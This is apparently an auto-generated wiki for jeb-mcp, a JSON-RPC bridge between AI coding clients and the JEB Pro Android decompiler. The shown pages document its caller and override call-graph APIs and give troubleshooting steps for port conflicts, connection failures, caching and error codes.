5. Returns a list of tuples containing caller addresses and details

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:598-627]()

### get_method_overrides

```python
get_method_overrides(
    filepath: str,           # Absolute path to APK file
    method_signature: str    # Fully-qualified signature, e.g. "Lcom/abc/Foo;->bar()V"
) -> list[(str, str)]       # Returns list of (override_signature, detail) tuples
```

This method identifies all methods that override the specified base method in subclasses. It queries JEB's inheritance hierarchy using `Actions.QUERY_OVERRIDES`.

**Implementation Details:**

The method performs these steps:
1. Loads the APK using `getOrLoadApk(filepath)`
2. Retrieves the DEX unit and locates the target method
3. Creates an `ActionOverridesData` object to store results
4. Executes `Actions.QUERY_OVERRIDES` on the method's item ID
5. Returns a list of tuples containing override addresses and details

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:631-655]()

## Data Flow Architecture

```mermaid
graph TB
    Client["AI Client<br/>(RooCode/Cline/Cursor)"]
    FastMCP["FastMCP Server<br/>server.py"]
    Plugin["MCP.py Plugin"]
    JEB_Actions["JEB Actions API<br/>QUERY_XREFS<br/>QUERY_OVERRIDES"]
    
    subgraph "Analysis Data Structures"
        XrefData["ActionXrefsData<br/>stores caller info"]
        OverrideData["ActionOverridesData<br/>stores override info"]
    end
    
    subgraph "DEX Unit Components"
        DexUnit["IDexUnit<br/>codeUnit"]
        Method["IMethod<br/>target method"]
        ItemId["method.getItemId()"]
    end
    
    Client -->|"MCP: get_method_callers"| FastMCP
    Client -->|"MCP: get_method_overrides"| FastMCP
    FastMCP -->|"JSON-RPC request"| Plugin
    
    Plugin -->|"1. getOrLoadApk"| DexUnit
    Plugin -->|"2. getMethod"| Method
    Method -->|"provides"| ItemId
    
    Plugin -->|"3a. prepareExecution<br/>QUERY_XREFS"| JEB_Actions
    Plugin -->|"3b. prepareExecution<br/>QUERY_OVERRIDES"| JEB_Actions
    
    JEB_Actions -->|"populates"| XrefData
    JEB_Actions -->|"populates"| OverrideData
    
    XrefData -->|"getAddresses()<br/>getDetails()"| Plugin
    OverrideData -->|"getAddresses()<br/>getDetails()"| Plugin
    
    Plugin -->|"list[(address, detail)]"| FastMCP
    FastMCP -->|"MCP response"| Client
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:598-655]()

## Execution Sequence

```mermaid
sequenceDiagram
    participant Client as AI Client
    participant MCP as FastMCP Server
    participant Plugin as MCP.py Plugin
    participant JEB as JEB Core APIs
    participant Dex as IDexUnit
    
    Note over Client,Dex: Example: Finding callers of onCreate()
    
    Client->>MCP: get_method_callers(filepath, method_sig)
    activate MCP
    
    MCP->>Plugin: JSON-RPC: get_method_callers
    activate Plugin
    
    Plugin->>Plugin: getOrLoadApk(filepath)
    Plugin->>Dex: getDex()
    activate Dex
    Dex-->>Plugin: codeUnit
    deactivate Dex
    
    Plugin->>Dex: getMethod(method_signature)
    activate Dex
    Dex-->>Plugin: IMethod instance
    deactivate Dex
    
    Plugin->>Plugin: Create ActionXrefsData()
    Plugin->>Plugin: Create ActionContext(QUERY_XREFS)
    
    Plugin->>JEB: prepareExecution(actionContext, xrefsData)
    activate JEB
    Note over JEB: Analyzes bytecode<br/>cross-references
    JEB-->>Plugin: true (success)
    deactivate JEB
    
    Plugin->>Plugin: Extract addresses and details<br/>from xrefsData
    
    Plugin-->>MCP: list[(caller_addr, detail)]
    deactivate Plugin
    
    MCP-->>Client: Return caller list
    deactivate MCP
    
    Note over Client: Process results to<br/>build call graph
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:598-627]()

## Understanding Return Values

Both `get_method_callers` and `get_method_overrides` return a list of tuples with the format:

```
[(address_string, detail_string), ...]
```

### Address Field

The `address` field contains the fully-qualified signature of the calling/overriding method, following JEB's internal signature format:

- Format: `Lpackage/Class;->methodName(params)returnType`
- Example: `Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V`

This signature can be used directly in subsequent API calls such as `get_method_decompiled_code`.

### Detail Field

The `detail` field provides contextual information about the reference:

For **callers**: Indicates the type of call instruction (invoke-virtual, invoke-static, invoke-direct, etc.)

For **overrides**: Indicates the relationship (e.g., "override", "implementation")

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:619-626](), [jeb-mcp/src/jeb_mcp/MCP.py:651-654]()

## Example Workflow: Tracing onCreate Execution

This workflow demonstrates how to trace all execution paths that lead to or originate from an Activity's `onCreate` method.

### Step 1: Find Direct Callers

```python
# Find who calls MainActivity.onCreate
callers = get_method_callers(
    filepath="/path/to/app.apk",
    method_signature="Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V"
)

# Result example:
# [
#   ("Landroid/app/ActivityThread;->performLaunchActivity(...)V", "invoke-virtual"),
#   ("Lcom/example/BaseActivity;->onCreate(Landroid/os/Bundle;)V", "invoke-super")
# ]
```

### Step 2: Find Overriding Methods

```python
# Find which subclasses override this method
overrides = get_method_overrides(
    filepath="/path/to/app.apk",
    method_signature="Lcom/example/MainActivity;->onCreate(Landroid/os/Bundle;)V"
)

# Result example:
# [
#   ("Lcom/example/DebugMainActivity;->onCreate(Landroid/os/Bundle;)V", "override"),
#   ("Lcom/example/TestMainActivity;->onCreate(Landroid/os/Bundle;)V", "override")
# ]
```

### Step 3: Build Call Graph Recursively

```mermaid
graph TD
    ActivityThread["Landroid/app/ActivityThread;->performLaunchActivity"]
    BaseOnCreate["Lcom/example/BaseActivity;->onCreate"]
    MainOnCreate["Lcom/example/MainActivity;->onCreate"]
    DebugOnCreate["Lcom/example/DebugMainActivity;->onCreate"]
    TestOnCreate["Lcom/example/TestMainActivity;->onCreate"]
    
    ActivityThread -->|"invoke-virtual"| MainOnCreate
    BaseOnCreate -->|"invoke-super"| MainOnCreate
    MainOnCreate -.->|"overridden by"| DebugOnCreate
    MainOnCreate -.->|"overridden by"| TestOnCreate
    
    style MainOnCreate stroke-width:3px
```

### Step 4: Decompile Each Node

For each method in the call graph, retrieve the decompiled code:

```python
for caller_sig, detail in callers:
    code = get_method_decompiled_code(
        filepath="/path/to/app.apk",
        method_signature=caller_sig
    )
    # Analyze the decompiled code
```

Sources: [jeb-mcp/src/jeb_mcp/server_generated.py:120-151]()

## Common Analysis Patterns

### Pattern 1: Finding Entry Points

To understand how a malicious or interesting method can be reached from exported components:

1. Start with an exported Activity (from `get_all_exported_activities`)
2. Get the Activity's lifecycle methods (onCreate, onResume, etc.)
3. For each lifecycle method, recursively call `get_method_callers`
4. Build a graph showing all paths from external entry points to the target method

### Pattern 2: Analyzing Polymorphism

To understand how a base method is implemented across a class hierarchy:

1. Identify a base class method (e.g., `Landroid/view/View;->onTouchEvent`)
2. Call `get_method_overrides` to find all implementations
3. Decompile each override to compare implementations
4. Identify patterns or security-relevant variations

### Pattern 3: Dead Code Detection

To find methods that are never called:

1. Get all methods in a class using `get_class_methods`
2. For each method, call `get_method_callers`
3. Methods with empty caller lists are potentially dead code
4. Cross-reference with entry points to confirm

Sources: [jeb-mcp/src/jeb_mcp/server_generated.py:182-194]()

## Internal Implementation: ActionContext System

Both `get_method_callers` and `get_method_overrides` use JEB's `ActionContext` system to query analysis results.

### ActionContext Construction

```python
# For callers
actionXrefsData = ActionXrefsData()
actionContext = ActionContext(
    codeUnit,                    # The DEX unit
    Actions.QUERY_XREFS,        # Action type: cross-references
    method.getItemId(),         # Target method's unique ID
    None                         # Options (unused)
)
```

```python
# For overrides
data = ActionOverridesData()
actionContext = ActionContext(
    codeUnit,                    # The DEX unit
    Actions.QUERY_OVERRIDES,    # Action type: inheritance
    method.getItemId(),         # Target method's unique ID
    None                         # Options (unused)
)
```

The `prepareExecution` method performs the actual analysis and populates the data objects.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:615-619](), [jeb-mcp/src/jeb_mcp/MCP.py:648-651]()

### Result Extraction

```python
if codeUnit.prepareExecution(actionContext, actionXrefsData):
    for i in range(actionXrefsData.getAddresses().size()):
        ret.append((
            actionXrefsData.getAddresses()[i],
            actionXrefsData.getDetails()[i]
        ))
```

The loop iterates through parallel arrays:
- `getAddresses()`: Returns method signatures
- `getDetails()`: Returns contextual information

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:619-626]()

## Limitations and Considerations

### Reflection and Dynamic Calls

The call graph analysis only identifies **static call relationships** visible in the bytecode. Methods invoked through reflection (`Method.invoke()`) or dynamic proxies are not detected.

### Native Methods

Calls from native code (JNI) to Java methods are not tracked. Only Java-to-Java calls are analyzed.

### Performance

Call graph queries can be expensive for large methods with many callers. The system caches loaded APKs (up to 10 in the artifact queue) but does not cache call graph results between queries.

### Cross-APK References

The analysis is limited to a single APK. Calls to methods in Android framework classes or other APKs are not resolved.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:333-403]()

## Integration with Other APIs

Call graph analysis is most powerful when combined with other jebmcp capabilities:

| Combined Operation | Purpose |
|-------------------|---------|
| `get_method_callers` + `get_method_decompiled_code` | Understand how a method is used by examining caller implementations |
| `get_method_overrides` + `get_class_methods` | Map complete class hierarchies with all methods |
| `get_superclass` + `get_method_overrides` | Navigate inheritance tree bidirectionally |
| `get_method_callers` + `rename_method_name` | Safely rename methods after verifying all call sites |

For class introspection APIs, see [Class Introspection](#4.5). For refactoring operations, see [Refactoring Operations](#4.6).

## Error Handling

Both methods raise exceptions for invalid inputs:

```python
if method is None:
    raise Exception("Method not found: %s" % method_signature)
```

Common error scenarios:

| Error | Cause | Solution |
|-------|-------|----------|
| "Method not found" | Invalid signature format or method doesn't exist | Verify signature using `get_class_methods` first |
| `None` returned | `filepath` or `method_signature` is empty | Check parameter values |
| Empty list | Method has no callers/overrides | This is valid; method may be unused or terminal in hierarchy |

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:613-614](), [jeb-mcp/src/jeb_mcp/MCP.py:646-647]()

---

# Page: Troubleshooting

# Troubleshooting

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [README.md](README.md)
- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)

</details>



This page provides diagnostic procedures and solutions for common issues encountered when running the jebmcp system. It covers the complete error lifecycle from the JEB Pro plugin through the FastMCP server to the client tools (RooCode, Cline, Cursor).

For specific issue categories, see:
- [Connection Issues](#8.1) - Problems connecting FastMCP server to JEB plugin
- [Plugin Loading Errors](#8.2) - Issues starting the MCP.py plugin in JEB Pro
- [API Call Failures](#8.3) - Errors during decompilation, analysis, or refactoring operations

For initial setup instructions, see [Quick Start](#1.1).

---

## System Health Verification

The jebmcp system consists of two cooperating servers that must both be operational. Use this diagnostic flowchart to identify which component is failing:

**Diagnostic Flowchart: System Health Check**

```mermaid
flowchart TD
    Start["Start Troubleshooting"]
    
    CheckJEB{"Is JEB Pro<br/>application running?"}
    CheckPlugin{"Can you see<br/>'[MCP] Server started'<br/>in JEB logger?"}
    CheckPort{"Is port 16161<br/>listening?"}
    CheckFastMCP{"Can FastMCP<br/>server start?"}
    CheckClient{"Can client<br/>connect via stdio?"}
    CheckAPI{"Do API calls<br/>return results?"}
    
    FixJEB["Solution: Start JEB Pro<br/>application"]
    FixPlugin["Solution: Run MCP.py<br/>script in JEB<br/>File->Scripts->MCP"]
    FixPort["Solution: Kill process<br/>using port 16161<br/>or restart JEB"]
    FixFastMCP["Solution: Check Python ≥3.11<br/>Install uv and fastmcp<br/>See Installation"]
    FixClient["Solution: Check mcp.json<br/>command and args<br/>See Configuration"]
    FixAPI["Solution: Check error<br/>message details<br/>See API Call Failures"]
    
    Success["System Operational"]
    
    Start --> CheckJEB
    CheckJEB -->|No| FixJEB
    CheckJEB -->|Yes| CheckPlugin
    
    CheckPlugin -->|No| FixPlugin
    CheckPlugin -->|Yes| CheckPort
    
    CheckPort -->|No| FixPort
    CheckPort -->|Yes| CheckFastMCP
    
    CheckFastMCP -->|No| FixFastMCP
    CheckFastMCP -->|Yes| CheckClient
    
    CheckClient -->|No| FixClient
    CheckClient -->|Yes| CheckAPI
    
    CheckAPI -->|No| FixAPI
    CheckAPI -->|Yes| Success
    
    FixJEB --> CheckJEB
    FixPlugin --> CheckPlugin
    FixPort --> CheckPort
    FixFastMCP --> CheckFastMCP
    FixClient --> CheckClient
    FixAPI --> CheckAPI
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:296-320](), [jeb-mcp/src/jeb_mcp/server.py:58-69]()

---

## Quick Diagnostic Commands

Run these commands in sequence to identify the failing component:

| Step | Command | Expected Output | If Failed |
|------|---------|-----------------|-----------|
| 1. Check JEB Plugin | Look in JEB logger window | `[MCP] Server started at http://127.0.0.1:16161` | See [Plugin Loading Errors](#8.2) |
| 2. Check Port Binding | `netstat -an \| grep 16161` (Linux/Mac)<br/>`netstat -an \| findstr 16161` (Windows) | `127.0.0.1:16161` listening | Port conflict - restart JEB or kill conflicting process |
| 3. Check FastMCP Server | Run `uv --directory jeb-mcp/src/jeb_mcp run server.py` | Server starts without errors | See [Configuration](#5) for dependencies |
| 4. Test Connection | Use `check_connection` tool from client | `Successfully connected to JEB Pro` | See [Connection Issues](#8.1) |

---

## Error Propagation Architecture

Understanding how errors flow through the system helps diagnose their origin:

**Error Flow: From JEB to Client**

```mermaid
sequenceDiagram
    participant Client as "AI Client<br/>(RooCode/Cline)"
    participant FastMCP as "FastMCP Server<br/>server.py"
    participant HTTP as "HTTP Connection<br/>localhost:16161"
    participant Plugin as "MCP.py Plugin<br/>JSONRPCRequestHandler"
    participant JEB as "JEB Core APIs"
    
    Note over Client,JEB: Error Scenario Examples
    
    rect rgb(240, 240, 240)
        Note over Client,JEB: Case 1: JEB Plugin Not Running
        Client->>FastMCP: MCP tool call
        FastMCP->>HTTP: POST /mcp
        HTTP--xFastMCP: Connection refused
        FastMCP-->>Client: "Failed to connect to JEB Pro!"<br/>+ keyboard shortcut hint
    end
    
    rect rgb(240, 240, 240)
        Note over Client,JEB: Case 2: Method Not Found
        Client->>FastMCP: unknown_method()
        FastMCP->>Plugin: JSON-RPC request
        Plugin->>Plugin: RPCRegistry.dispatch()
        Plugin-->>FastMCP: error -32601<br/>"Method not found"
        FastMCP-->>Client: Exception with error details
    end
    
    rect rgb(240, 240, 240)
        Note over Client,JEB: Case 3: JEB API Error
        Client->>FastMCP: get_method_decompiled_code()
        FastMCP->>Plugin: JSON-RPC request
        Plugin->>JEB: getMethod(signature)
        JEB-->>Plugin: null (not found)
        Plugin-->>FastMCP: error -32603<br/>"Internal error" + traceback
        FastMCP-->>Client: Exception with full stacktrace
    end
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/MCP.py:178-252]()

---

## Common Error Patterns

### Pattern 1: Connection Refused

**Symptom:**
```
Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP (Ctrl+Alt+M) to start the server?
```

**Root Causes:**
1. MCP.py plugin not started in JEB Pro
2. JEB Pro application not running
3. Plugin crashed during initialization

**Solution Steps:**
1. Verify JEB Pro is running
2. Open `File -> Scripts -> Scripts selector...` in JEB Pro
3. Navigate to `jeb-mcp/src/jeb_mcp/MCP.py`
4. Click "Execute" and verify logger shows `[MCP] Server started at http://127.0.0.1:16161`

Sources: [jeb-mcp/src/jeb_mcp/server.py:58-69]()

---

### Pattern 2: Port Already in Use

**Symptom in JEB Logger:**
```
[MCP] Error: Port 16161 is already in use
```

**Root Causes:**
1. Previous JEB instance still running
2. Another application using port 16161
3. MCP.py script executed multiple times without termination

**Solution Steps:**
1. Close all JEB Pro instances
2. Kill processes on port 16161:
   - Linux/Mac: `lsof -ti:16161 | xargs kill -9`
   - Windows: `netstat -ano | findstr 16161` then `taskkill /PID <pid> /F`
3. Restart JEB Pro and run MCP.py once

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:308-315]()

---

### Pattern 3: File Not Found

**Symptom:**
```
JSON-RPC error -32603: Internal error
File not found: /path/to/app.apk
```

**Root Causes:**
1. Relative file paths instead of absolute paths
2. Path separators incorrect for OS (Windows vs Unix)
3. File moved or deleted after initial reference

**Solution:**
All file path parameters must be **absolute paths**. Convert relative paths:

```python
# Wrong - relative path
filepath = "app.apk"

# Correct - absolute path
import os
filepath = os.path.abspath("app.apk")
```

**Affected Methods:**
- `get_manifest(filepath)`
- `get_method_decompiled_code(filepath, method_signature)`
- `get_class_decompiled_code(filepath, class_signature)`
- All methods in [API Reference](#4)

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:368-369]()

---

### Pattern 4: Invalid Signature Format

**Symptom:**
```
[MCP] Class not found: MainActivity
```

**Root Cause:**
Method and class signatures must use Java internal format with `L` prefix and `;` suffix.

**Signature Format Reference:**

| Type | Incorrect | Correct |
|------|-----------|---------|
| Package | `com/abc/` | `Lcom/abc/` |
| Class | `com.abc.Foo` or `com/abc/Foo` | `Lcom/abc/Foo;` |
| Method | `com.abc.Foo.bar()` | `Lcom/abc/Foo;->bar()V` |
| Field | `com.abc.Foo.flag1` | `Lcom/abc/Foo;->flag1:Z` |

For detailed format rules, see [Signature Format Reference](#4.7).

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:526-533](), [jeb-mcp/src/jeb_mcp/MCP.py:562-569]()

---

### Pattern 5: Empty or Null Results

**Symptom:**
The API returns `"success"` string instead of expected data.

**Root Cause:**
JEB Core API returned `null`, which FastMCP converts to `"success"` for LLM compatibility.

**Example Scenarios:**
1. Class/method signature not found in APK
2. Non-APK file (JAR, DEX) passed to manifest methods
3. Decompiler unavailable for code unit

**Debugging:**
Check JEB logger for warnings like:
```
[MCP] Class not found: Lcom/example/Foo;
Cannot acquire decompiler for unit: ...
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:47-50](), [jeb-mcp/src/jeb_mcp/MCP.py:545-547]()

---

## Error Code Reference

The JSON-RPC error codes returned by the plugin follow the JSON-RPC 2.0 specification:

| Code | Constant | Meaning | Common Causes |
|------|----------|---------|---------------|
| `-32700` | Parse Error | Invalid JSON in request body | Malformed client request |
| `-32600` | Invalid Request | JSON-RPC protocol violation | Missing `jsonrpc`, `method`, or `id` fields |
| `-32601` | Method Not Found | RPC method doesn't exist | Typo in method name, using old API version |
| `-32602` | Invalid Params | Wrong number/type of parameters | Missing required arguments, incorrect signature format |
| `-32603` | Internal Error | Server-side exception | JEB API failure, decompiler error, see `data` field for traceback |
| `-32098` | Custom: Invalid Endpoint | Wrong HTTP path | Must use `/mcp` endpoint (not other paths) |

**Error Response Structure:**
```json
{
  "jsonrpc": "2.0",
  "error": {
    "code": -32603,
    "message": "Internal error (please report a bug)",
    "data": "Traceback (most recent call last):\n  File ...\n..."
  },
  "id": 123
}
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:83-88](), [jeb-mcp/src/jeb_mcp/MCP.py:164-176]()

---

## Debug Mode: Manual JSON-RPC Testing

You can bypass the FastMCP server and test the JEB plugin directly using HTTP:

**Manual Connection Test:**

```bash
curl -X POST http://localhost:16161/mcp \
  -H "Content-Type: application/json" \
  -d '{
    "jsonrpc": "2.0",
    "method": "ping",
    "params": [],
    "id": 1
  }'
```

**Expected Response:**
```json
{"jsonrpc": "2.0", "result": "pong", "id": 1}
```

**Test Decompilation:**
```bash
curl -X POST http://localhost:16161/mcp \
  -H "Content-Type: application/json" \
  -d '{
    "jsonrpc": "2.0",
    "method": "get_class_decompiled_code",
    "params": ["/absolute/path/to/app.apk", "Lcom/example/MainActivity;"],
    "id": 2
  }'
```

This bypasses the FastMCP server and directly tests the JEB plugin's JSON-RPC implementation.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:178-252](), [jeb-mcp/src/jeb_mcp/server.py:15-54]()

---

## Timeout Issues

**Configuration:**
Default timeout in client configs is `1800` seconds (30 minutes).

```json
{
  "mcpServers": {
    "jeb": {
      "timeout": 1800
    }
  }
}
```

**Causes of Timeout:**
1. Large APK file (>100MB) taking long to load
2. Complex method decompilation (obfuscated code)
3. First-time artifact loading (slower than cached)

**Solutions:**
1. Increase timeout for large APKs: `"timeout": 3600`
2. Pre-load APK by calling `get_manifest()` first
3. Use simpler methods (e.g., `get_class_methods()`) before decompilation

Sources: [README.md:63](), [sample_cline_mcp_settings.json]()

---

## Artifact Cache Issues

The plugin maintains a FIFO cache of up to **10 APK artifacts** to prevent memory exhaustion.

**Cache Behavior Decision Tree:**

```mermaid
flowchart TD
    Request["API Call with filepath"]
    
    CheckCache{"Is APK already<br/>in cache?"}
    CheckSize{"Is cache size<br/>< 10?"}
    
    EvictOldest["Evict oldest artifact<br/>from queue<br/>destroyLiveArtifact()"]
    LoadNew["Load new APK<br/>processArtifact()"]
    ClearCache["Clear apk_cached_data<br/>dictionary"]
    UseExisting["Use existing<br/>artifact"]
    
    AddToQueue["Add to artifactQueue<br/>FIFO ordering"]
    
    Success["Return artifact"]
    
    Request --> CheckCache
    CheckCache -->|Yes| UseExisting
    CheckCache -->|No| CheckSize
    
    CheckSize -->|Yes| LoadNew
    CheckSize -->|No| EvictOldest
    
    EvictOldest --> LoadNew
    LoadNew --> ClearCache
    ClearCache --> AddToQueue
    AddToQueue --> Success
    
    UseExisting --> Success
```

**Implications:**
1. After 10 different APKs are loaded, the 11th will evict the first
2. Re-analyzing an evicted APK requires full reload (slow)
3. Cache is **per-session** - cleared when JEB restarts

**Logger Output:**
```
Unloading artifact: /path/to/old.apk because queue size limit exceeded
```

**Optimization:**
Analyze related classes/methods from the same APK consecutively to benefit from caching.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:333-403](), [jeb-mcp/src/jeb_mcp/MCP.py:355]()

---

## Python Version Conflicts

The system uses **two different Python environments**:

| Component | Python Version | Runtime |
|-----------|---------------|---------|
| FastMCP Server (`server.py`) | Python ≥3.11 | CPython via `uv` |
| JEB Plugin (`MCP.py`) | Python 2.7 | Jython inside JEB Pro |

**Common Issues:**

### Issue: Python 3.11+ Not Found

**Symptom:**
```
command not found: uv
```

**Solution:**
Install `uv` package manager: https://docs.astral.sh/uv/getting-started/installation/

### Issue: Jython Compatibility Errors

**Symptom:**
```
SyntaxError: invalid syntax in MCP.py
```

**Cause:**
Using Python 3 syntax in `MCP.py` (f-strings, type hints with `|`, `match/case`, etc.)

**Solution:**
`MCP.py` must remain Python 2.7 compatible. Use:
- `"string {0}".format(var)` instead of f-strings
- `isinstance(x, (A, B))` instead of union types
- Manual type checking instead of `typing` module

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:1-2](), [jeb-mcp/src/jeb_mcp/MCP.py:22-23](), [README.md:10-14]()

---

## Logging and Diagnostics

### JEB Plugin Logging

The plugin logs to JEB Pro's logger window (not stdout). Key log prefixes:

| Prefix | Meaning | Location |
|--------|---------|----------|
| `[MCP] Plugin loaded` | Plugin initialized | [MCP.py:820]() |
| `[MCP] Plugin running` | Server thread started | [MCP.py:826]() |
| `[MCP] Server started at http://...` | HTTP server listening | [MCP.py:302-305]() |
| `[MCP] Error: Port ... already in use` | Binding failed | [MCP.py:312]() |
| `[MCP] Class not found: ...` | Invalid signature | [MCP.py:550-551]() |
| `Unloading artifact: ... because queue size limit exceeded` | Cache eviction | [MCP.py:386-388]() |

### FastMCP Server Logging

The FastMCP server uses `log_level="ERROR"` to avoid spamming Cline with debug output.

To enable debug logging for troubleshooting:
```python
# In server.py, change line 10:
mcp = FastMCP("github.com/flankerhqd/jeb-pro-mcp", log_level="DEBUG")
```

This will show all JSON-RPC requests and responses in the client's console.

Sources: [jeb-mcp/src/jeb_mcp/server.py:9-10](), [jeb-mcp/src/jeb_mcp/MCP.py:254-256]()

---

## Advanced: Thread Safety

The JEB plugin uses a **daemon thread** for the HTTP server, which can cause subtle issues:

**Thread Architecture:**

```mermaid
flowchart LR
    JEB_Main["JEB Main Thread<br/>GUI Event Loop"]
    Server_Thread["Daemon Thread<br/>HTTPServer.serve_forever()"]
    Request_Handler["Request Handler Thread<br/>JSONRPCRequestHandler"]
    JEB_API["JEB Core APIs<br/>DecompilerHelper, etc"]
    
    JEB_Main -->|"MCP.run(ctx)"| Server_Thread
    Server_Thread -->|"spawns per request"| Request_Handler
    Request_Handler -->|"calls"| JEB_API
    
    JEB_Main -.->|"shares state"| JEB_API
    
    style Server_Thread fill:#f9f9f9
    style Request_Handler fill:#f9f9f9
```

**Thread Safety Issues:**

1. **JEB API Not Thread-Safe**: Some JEB APIs assume single-threaded access. This can cause rare race conditions.

2. **Artifact Queue Not Locked**: The `artifactQueue` list is accessed without synchronization.

**Symptoms:**
- Rare crashes with `ConcurrentModificationException`
- Inconsistent decompilation results
- Plugin hangs under heavy load

**Workaround:**
Execute API calls sequentially, not in parallel. Most AI clients do this naturally.

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:272-281](), [jeb-mcp/src/jeb_mcp/MCP.py:333-353]()

---

## When to Report a Bug

Report issues at https://github.com/flankerhqd/jebmcp/issues if:

1. **Error Code -32603** with message `"Internal error (please report a bug)"` appears
2. JEB plugin crashes with Java exception in logger
3. Decompiler produces incorrect results (not empty, but wrong)
4. Cache eviction causes JEB to freeze
5. Any error message explicitly says "please report a bug"

**Include in Bug Report:**
- JEB Pro version and OS
- Complete error message from `error.data` field
- APK file size and structure (if shareable)
- Steps to reproduce
- JEB logger output

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:226-232]()

---

# Page: Connection Issues

# Connection Issues

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [jeb-mcp/src/jeb_mcp/MCP.py](jeb-mcp/src/jeb_mcp/MCP.py)
- [jeb-mcp/src/jeb_mcp/server.py](jeb-mcp/src/jeb_mcp/server.py)

</details>



This page documents troubleshooting procedures for connection failures between the FastMCP server ([jeb-mcp/src/jeb_mcp/server.py]()) and the JEB Pro plugin ([jeb-mcp/src/jeb_mcp/MCP.py]()). Connection issues prevent MCP tools from communicating with JEB Pro's analysis capabilities.

For general setup instructions, see [Quick Start](#1.1). For API call failures after successful connection, see [API Call Failures](#8.3).

## Connection Architecture

The jebmcp system uses a JSON-RPC over HTTP connection between two separate Python processes:

### Connection Flow Diagram

```mermaid
sequenceDiagram
    participant Client as "AI Client (RooCode/Cline)"
    participant Server as "server.py<br/>(FastMCP)"
    participant Plugin as "MCP.py<br/>(JEB Plugin)"
    participant JEB as "JEB Pro Process"
    
    Note over Client,JEB: Successful Connection Flow
    
    Client->>Server: Start FastMCP via stdio
    activate Server
    
    Server->>Server: check_connection() called
    Server->>Plugin: HTTP POST localhost:16161/mcp<br/>{"method":"ping"}
    
    alt Plugin Running
        Plugin->>Plugin: @jsonrpc ping()
        Plugin-->>Server: {"result":"pong"}
        Server-->>Client: "Successfully connected to JEB Pro"
    else Plugin Not Running
        Server--xPlugin: Connection refused
        Server-->>Client: "Failed to connect to JEB Pro!<br/>Did you run Edit -> Scripts -> MCP?"
    end
    
    deactivate Server
```

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/server.py:58-68](), [jeb-mcp/src/jeb_mcp/MCP.py:327-330]()

### Network Connection Details

| Component | Description | Code Reference |
|-----------|-------------|----------------|
| **Transport** | HTTP/1.1 over TCP | [jeb-mcp/src/jeb_mcp/server.py:18]() |
| **Host** | `127.0.0.1` (localhost only) | [jeb-mcp/src/jeb_mcp/MCP.py:264]() |
| **Port** | `16161` | [jeb-mcp/src/jeb_mcp/MCP.py:265]() |
| **Endpoint** | `/mcp` | [jeb-mcp/src/jeb_mcp/server.py:30](), [jeb-mcp/src/jeb_mcp/MCP.py:182]() |
| **Protocol** | JSON-RPC 2.0 | [jeb-mcp/src/jeb_mcp/server.py:19-24]() |
| **Client** | `http.client.HTTPConnection` | [jeb-mcp/src/jeb_mcp/server.py:18]() |
| **Server** | `BaseHTTPServer.HTTPServer` | [jeb-mcp/src/jeb_mcp/MCP.py:299-301]() |

Sources: [jeb-mcp/src/jeb_mcp/server.py:15-54](), [jeb-mcp/src/jeb_mcp/MCP.py:259-320]()

## Common Connection Problems

### Problem 1: Plugin Not Started

**Symptom**: `check_connection()` returns "Failed to connect to JEB Pro! Did you run Edit -> Scripts -> MCP (Ctrl+Alt+M) to start the server?"

**Cause**: The MCP.py plugin has not been executed in JEB Pro, so no server is listening on port 16161.

**Resolution**:

1. Open JEB Pro application
2. Navigate to **File → Scripts → MCP** (or press **Ctrl+Alt+M** on Windows/Linux, **Ctrl+Option+M** on macOS)
3. Verify console output shows: `[MCP] Server started at http://127.0.0.1:16161`
4. Retry the connection

The plugin must be manually started each time JEB Pro launches, as it is not automatically loaded.

Sources: [jeb-mcp/src/jeb_mcp/server.py:58-68](), [jeb-mcp/src/jeb_mcp/MCP.py:822-826]()

### Problem 2: Port Already in Use

**Symptom**: JEB Pro console shows `[MCP] Error: Port 13337 is already in use` (note: error message incorrectly references port 13337 instead of 16161)

**Cause**: Another process is bound to port 16161, or a previous MCP.py instance did not properly shut down.

### Port Conflict Detection Flow

```mermaid
flowchart TD
    Start["Server.start() called"] --> CreateThread["Create daemon thread"]
    CreateThread --> BindPort["HTTPServer bind to<br/>127.0.0.1:16161"]
    
    BindPort -->|Success| Listen["serve_forever()"]
    BindPort -->|OSError errno 98/10048| PortError["Print port in use error"]
    
    PortError --> SetFlag["self.running = False"]
    SetFlag --> End["Thread exits"]
    
    Listen --> Running["Server operational"]
    
    style PortError fill:#ffcccc
    style SetFlag fill:#ffcccc
```

Sources: [jeb-mcp/src/jeb_mcp/MCP.py:296-320]()

**Resolution**:

1. **Identify the process using port 16161**:
   ```bash
   # Linux/macOS
   lsof -i :16161
   
   # Windows
   netstat -ano | findstr :16161
   ```

2. **If previous MCP.py instance**: Close and restart JEB Pro

3. **If external process**: Either terminate that process or modify the port configuration (requires code changes to both [MCP.py:265]() and [server.py:18]())

